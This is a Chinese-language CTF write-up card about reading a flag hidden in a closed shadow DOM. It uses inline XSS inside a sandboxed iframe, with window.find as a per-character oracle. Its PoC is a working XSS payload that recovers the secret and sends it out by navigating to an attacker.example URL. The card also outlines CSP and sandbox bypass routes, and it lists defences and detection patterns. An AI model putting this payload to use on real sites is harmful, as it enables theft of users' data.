---
id: ctf-web-shadow-dom-window-find-char-oracle-exfil
title: closed shadow DOM 藏 flag：iframe srcdoc 内联 XSS 用 window.find 逐字符搜索影子树，写 top 文档外带
type: scenario
domain: ctf
path: ctf/web
technique: closed-shadow-dom-window-find-char-oracle
tags:
- ctf
- xss
- shadow-dom
- window-find
- iframe
- srcdoc
- sandbox
- csp
- bot
- exfil
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1064
  verified_at: '2026-12-11T13:13:32+08:00'
  notes: 已对照原文与8图核对：bot将flag写localStorage、iframe.ejs以closed shadow DOM藏flag并删除localStorage、innerHTML注入payload、window.find逐字符oracle、top.document写入外带、图6 webhook收到flag{1_10v3_d3p3rc4t3d_1_h0p3_y0u_d0_t00}均与卡片一致；原文公开exp存在拼写/转义排版错误，卡片已按修正骨架描述并标confidence medium；无来源URL泄漏
url: /docs/ctf/web/ctf-web-shadow-dom-window-find-char-oracle-exfil/
draft: false
kb_aliases:
- closed shadow DOM 窃取
- window.find 逐字符 oracle
- attachShadow 藏 flag
- iframe srcdoc 内联 XSS
- sandbox allow-scripts allow-same-origin 逃逸
- top.document 写入外带
- Hacking Shadow DOM
---

## 一句话结论

Bot 把 flag 写进 localStorage 后，页面把它放进 `attachShadow({mode:"closed"})` 的封闭影子树并从 localStorage 删除，常规 DOM 查询与页面正则都看不到；但攻击者可以在 iframe srcdoc 内通过 `d.innerHTML = payload` 注入内联 XSS，利用 `window.find(前缀+候选字符, true, false, true)` 能搜索到封闭影子树内渲染文本的特性做逐字符 oracle，恢复完整 flag 后写入 top 文档/导航上下文外带。

## 原理

- **flag 的隐藏方式**：bot 在 newPage 里 `localStorage.setItem("secret", FLAG)`，随后打开带 payload 的页面。iframe 内脚本创建一个 `div` 并 `attachShadow({mode:"closed"})`，把 `localStorage.getItem("secret")` 的文本放进 shadow 内的 `span`，再 `removeItem`；closed 模式下外部拿不到 `shadowRoot` 引用，`document.querySelector`/正则在普通 DOM 树中也搜不到这段文本。
- **注入面**：页面把 payload 传给 `iframe.ejs`，其中 `let d = document.createElement("div"); d.innerHTML = "<%= payload %>";` 即服务端把 payload 拼进内联脚本字符串后写入 innerHTML，`<img src=x onerror=...>` 这类标签会被解析执行。父页对该 payload 只做了 `replace(/[^\S ]/g,'')`（去掉除空格外的空白字符），不影响标签/事件处理器，换行与制表符需改用空格或转义写法。
- **执行环境**：iframe 为 `srcdoc` 且 `sandbox="allow-scripts allow-same-origin"`，脚本可执行且与父页同源，因此可访问 `top.document`；CSP 为 `default-src 'none'; script-src 'self' 'unsafe-inline'`，内联事件处理器可执行，但外部资源加载被 default-src none 限制，外带需借用 top 文档/导航上下文。
- **window.find 是关键 oracle**：`window.find(string, caseSensitive, backwards, wrapAround)` 按浏览器的“页内查找”语义搜索当前窗口的渲染文本，能命中 shadow DOM（包括 closed）中已渲染的节点内容。攻击者维护已知前缀，逐个遍历可打印字符 c，若 `window.find(prefix + c, true, false, true)` 为真则把 c 追加到前缀，重复直到闭合 `}`，即可在看不到 DOM 的情况下恢复 flag。
- **外带路径**：恢复后把结果写入 `top.document.body.innerHTML`（同源可写），再借导航页/插入的请求把 flag 拼到外带地址。原文实测 webhook 收到 `?flag=flag{...}`，证明链路打通；其公开 exp 存在拼写与转义排版问题，按实际环境需修正。
- **边界**：window.find 是浏览器非标准 API，不同浏览器行为/是否搜索 closed shadow DOM 可能不同（原文 bot 为 Chromium）；若 sandbox 去掉 allow-same-origin 或 CSP 去掉 unsafe-inline/加 nonce，则注入/读取路径失效；flag 若不在渲染文本中（如仅存 JS 变量）window.find 搜不到。

## 触发条件

- Bot 会把 flag 渲染进页面（包括 shadow DOM）后访问攻击者 payload；
- 页面把 payload 以字符串拼接进内联脚本/HTML（`innerHTML`、模板字符串），且过滤只针对空白字符；
- iframe 同时允许脚本与同源（allow-scripts allow-same-origin），或存在其他能触达父页的同源上下文；
- 浏览器支持 window.find 且可搜索 shadow DOM；CSP 允许内联处理器。

## 利用步骤

1. 阅读 bot 源码，确认 flag 写入 localStorage、页面渲染位置与 sandbox/CSP 策略。
2. 构造内联 XSS（如 `<img src=x onerror="...">`），确认能在 iframe 中执行并可访问 `top`。
3. 在 onerror 中实现逐字符 oracle：`let f='flag{'; for(...){for(c=32..126){ if(window.find(f+c,true,false,true)){f+=c;break;} }}`。
4. 把 f 写入 top 文档/请求外带地址（注意 CSP 对外部资源的限制，选择 top 导航/写入后的页面行为）。
5. 提交 payload 给 bot（`POST /visit`），在接收端日志确认 flag；按实际返回调整行号/转义（原文需要对 payload 做十六进制转义以穿过空白过滤）。

## PoC

```html
<img src=x onerror="
let f='flag{';
for(let n=0;n<64;n++){
  for(let i=32;i<127;i++){
    let c=String.fromCharCode(i);
    if(window.find(f+c,true,false,true)){f+=c;break;}
  }
}
top.document.body.innerHTML+='<img src=x onerror=window.location=\'https://attacker.example/?f='+encodeURIComponent(f)+'\'>';
">
```

```text
# 原文公开 exp 存在拼写/转义错误，此处为修正后的最小骨架；
# 原文用 webhook 收到 flag=flag{1_10v3_d3p3rc4t3d_1_h0p3_y0u_d0_t00} 证明外带成功。
```

## 变体与关联

- closed shadow DOM 的其他读取面：`window.find`/`document.execCommand`、浏览器查找高亮、`getSelection`、粘贴/拖拽导出；常规 `querySelector` 无法穿透 closed 模式。
- iframe 沙箱逃逸面：allow-scripts + allow-same-origin 等价于同源脚本；无 allow-popups 时 `window.open` 被拦，可用 top 文档写入/表单提交/导航（参考 iframe 与 window.open 差异的公开研究）。
- CSP 绕过外带：default-src none 下可用同源端点、预开窗口、top 导航后再发请求等方式；如果 CSP 放开 connect-src/img-src 则直接 fetch/img 外带。
- 与普通存储型 XSS 卡的区别：flag 不落普通 DOM、不能直接读 textContent，必须用“页内查找”类 API 做 oracle。

## 检测与防御

- 不要把敏感数据渲染进任何可被页内查找/DOM 访问的文本节点，closed shadow DOM 不是安全边界；bot 应把 flag 只保留在服务端，或渲染在 bot 控制的隔离域。
- 对用户 payload 做 HTML/JS 上下文编码，禁止字符串拼接进内联脚本；CSP 使用 nonce/hash 而非 unsafe-inline，沙箱不要同时给 allow-scripts 与 allow-same-origin。
- 监控页面出现大量 `window.find(`、循环字符集、`top.document` 写入等特征；限制 bot 访问不可信页面的权限。
- 检测：bot 请求日志中 payload 含 `window.find`/`String.fromCharCode`/`top.document`；外带域名收到高熵查询串。
